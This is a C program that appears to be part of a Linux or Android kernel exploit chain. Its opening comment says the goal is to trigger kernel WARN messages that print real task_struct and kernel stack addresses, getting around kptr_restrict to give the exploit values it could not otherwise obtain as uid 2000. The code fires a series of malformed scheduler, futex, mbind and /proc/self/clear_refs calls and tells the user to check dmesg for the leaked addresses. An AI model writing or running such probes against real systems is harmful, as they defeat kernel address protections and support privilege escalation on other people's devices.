/* Can we trigger a WARN that prints "task: %p task.stack: %p" while staying
 * alive?
 *
 * The banner line uses plain %p (not %pK), so it always prints real addresses
 * regardless of kptr_restrict.  And a WARN does not kill the task when
 * panic_on_warn == 0.  So a willingly-triggerable WARN would hand us both
 * &current->task_struct and our kernel stack base -- exactly the two values the
 * exploit has never been able to obtain at uid 2000.
 *
 * WARN_ON_ONCE fires only once per site, so this is a probe for candidates, not
 * a repeatable primitive.  Try the syscalls that are known to reach WARN sites
 * with user-controlled inputs.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/syscall.h>
#include <unistd.h>

static void step(const char *what)
{
    printf("[wh] trying: %s\n", what);
    fflush(stdout);
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[wh] uid=%d\n", getuid());

    step("sched_setscheduler with bogus policy");
    struct sched_param sp = { .sched_priority = 0 };
    syscall(__NR_sched_setscheduler, 0, 9999, &sp);

    step("setpriority out of range");
    syscall(__NR_setpriority, PRIO_PROCESS, 0, -1000);

    step("sched_setattr with self-consistent but odd fields");
    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_DEADLINE;
    syscall(__NR_sched_setattr, 0, &a, 0);

    step("prctl PR_SET_MM (should be EPERM)");
    prctl(PR_SET_MM, 0, 0, 0, 0);

    step("futex with invalid ops");
    uint32_t x = 0;
    syscall(__NR_futex, &x, 999, 0, NULL, NULL, 0);

    step("mbind/migrate_pages (no NUMA -> ENOSYS?)");
    syscall(__NR_mbind, 0, 0, 0, 0, 0, 0);

    step("read /proc/self/clear_refs style writes");
    int fd = open("/proc/self/clear_refs", O_WRONLY);
    if (fd >= 0) { write(fd, "1", 1); close(fd); printf("[wh] clear_refs ok\n"); }

    step("done - check dmesg for WARNING lines");
    printf("[wh] finished uid=%d still alive\n", getuid());
    return 0;
}
